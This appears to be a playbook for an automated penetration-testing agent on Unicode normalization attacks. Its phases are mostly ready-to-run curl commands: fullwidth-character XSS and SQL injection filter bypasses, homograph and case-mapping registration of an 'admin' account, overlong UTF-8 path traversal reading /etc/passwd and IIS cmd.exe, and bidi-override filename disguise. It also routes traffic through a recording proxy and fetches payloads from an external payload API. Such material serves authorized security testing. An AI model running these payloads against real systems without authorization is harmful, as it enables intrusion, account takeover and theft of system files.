# Unicode Injection / Normalization Attacks

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=unicode-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Unicode normalization attacks exploit how applications transform Unicode characters during
input processing. When an app normalizes Unicode AFTER security checks (WAF, XSS filter,
SQLi filter), an attacker can use visually similar or decomposable Unicode characters to
bypass filters, then the normalization step converts them to the dangerous ASCII equivalents.

## Attack Classes

1. **Filter bypass via normalization** — Use fullwidth/halfwidth/decomposed characters that
   normalize to `<`, `>`, `'`, `"`, `/` after the security check
2. **Homograph attacks** — Visually identical characters from different scripts (Cyrillic а vs Latin a)
3. **Case mapping collisions** — Characters that map to the same lowercase form (Turkish İ → i)
4. **Overlong UTF-8** — Illegal multi-byte sequences that decode to ASCII (now blocked by modern parsers but test legacy)
5. **Bidi override injection** — Right-to-left override characters to disguise file extensions or URLs

## Phase 1 — Detect Normalization Behavior

```bash
# Test if the app normalizes fullwidth characters to ASCII
# Fullwidth < = ＜ (U+FF1C), Fullwidth > = ＞ (U+FF1E)
curl -s "$TARGET/?q=%EF%BC%9Cscript%EF%BC%9E" | grep -c "<script>"
# If <script> appears in response → app normalizes fullwidth to ASCII AFTER reflection

# Test NFKC normalization (common in Python/Java)
# ℀ (U+2100) normalizes to "a/c" in NFKC
# ﬁ (U+FB01) normalizes to "fi"
# ⁰ (U+2070) normalizes to "0"
curl -s "$TARGET/?q=%E2%84%80" | od -c | head
```

## Phase 2 — XSS via Unicode Normalization

```bash
# Fullwidth angle brackets bypass XSS filters
# ＜ = %EF%BC%9C, ＞ = %EF%BC%9E
PAYLOAD="%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E"
curl -s "$TARGET/?q=$PAYLOAD"

# Halfwidth katakana forms
# ｜ (U+FF5C) → | , ＇ (U+FF07) → '
PAYLOAD="%EF%BC%87%20OR%20%EF%BC%871%EF%BC%87=%EF%BC%871"
curl -s "$TARGET/?q=$PAYLOAD"

# Combining characters that decompose
# á (U+00E1) = a + combining acute (U+0301) in NFD
# If filter checks for "admin" but NFD decomposes differently
```

### Common Fullwidth→ASCII Mappings
```
＜ (U+FF1C) → <    %EF%BC%9C
＞ (U+FF1E) → >    %EF%BC%9E
＇ (U+FF07) → '    %EF%BC%87
＂ (U+FF02) → "    %EF%BC%82
／ (U+FF0F) → /    %EF%BC%8F
＼ (U+FF3C) → \    %EF%BC%BC
（ (U+FF08) → (    %EF%BC%88
） (U+FF09) → )    %EF%BC%89
； (U+FF1B) → ;    %EF%BC%9B
｛ (U+FF5B) → {    %EF%BD%9B
｝ (U+FF5D) → }    %EF%BD%9D
```

## Phase 3 — SQLi via Unicode Normalization

```bash
# Fullwidth single quote for SQL injection
# ＇ OR ＇1＇=＇1
curl -s "$TARGET/?id=%EF%BC%871%EF%BC%87%20OR%20%EF%BC%871%EF%BC%87%3D%EF%BC%871"

# Unicode minus (U+2212) vs hyphen-minus for comment
# SELECT * FROM users WHERE id = 1 −− (U+2212 instead of -)
```

## Phase 4 — Auth Bypass via Case Mapping

```bash
# Turkish İ (U+0130) lowercases to 'i' in Turkish locale but to 'i̇' in English
# German ß (U+00DF) uppercases to 'SS'
# If app checks "ADMIN" case-insensitively after Unicode uppercasing:
curl -s "$TARGET/register" -d "username=adm%C4%B1n"  # ı (U+0131) → I in Turkish uppercase → "ADMIN"

# Homograph: Register "аdmin" (Cyrillic а + Latin dmin)
# Visually identical to "admin" but different bytes
curl -s "$TARGET/register" -d "username=%D0%B0dmin"
```

## Phase 5 — Path Traversal via Overlong UTF-8

```bash
# Overlong encoding of / (0x2F):
# 2-byte: %C0%AF
# 3-byte: %E0%80%AF
# These are invalid UTF-8 but some parsers decode them
curl -s "$TARGET/%C0%AE%C0%AE%C0%AF%C0%AE%C0%AE%C0%AFetc%C0%AFpasswd"
curl -s "$TARGET/..%E0%80%AF..%E0%80%AFetc/passwd"

# IIS-specific Unicode path traversal (CVE-2000-0884 class)
curl -s "$TARGET/scripts/..%C0%AF../winnt/system32/cmd.exe"
```

## Phase 6 — Bidi Override Attacks

```
# Right-to-Left Override (U+202E) in filenames
# "harmless‮txt.exe" displays as "harmlessexe.txt" in some UIs
# Test file upload with bidi characters in filename
```

## Phase 7 — Validation

```bash
# Step 1: Confirm normalization happens (benign test)
curl -s "$TARGET/?q=%EF%BC%A1" | grep -c "A"  # Fullwidth A → A

# Step 2: Confirm filter blocks ASCII version
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?q=<script>alert(1)</script>"
# Expected: 403 or stripped

# Step 3: Confirm Unicode version bypasses filter
curl -s "$TARGET/?q=%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E"
# Expected: reflected as <script>alert(1)</script> after normalization

# All through recording proxy
```

## Severity Classification

| Finding | Severity |
|---|---|
| Unicode normalization → XSS bypass (stored) | Critical |
| Unicode normalization → SQLi bypass | Critical |
| Homograph → admin account registration | High |
| Case mapping → auth bypass | High |
| Unicode normalization → XSS bypass (reflected) | High |
| Overlong UTF-8 → path traversal | High |
| Bidi override → misleading filename display | Medium |
| Normalization behavior detected, no exploit | Informational |

## References

- HackTricks: Unicode Injection
- Unicode Security Guide (unicode.org/reports/tr36)
- PortSwigger: Unicode normalization vulnerabilities
- Real-world: Spotify homograph account takeover, GitHub username normalization bypass

## Handoff

After confirming Unicode bypass:
- Chain to the underlying vuln class (`xss`, `sql-injection`, `path-traversal-lfi-rfi`, `authentication-flow-bypass`)
- Run `triage-validation` on the combined finding
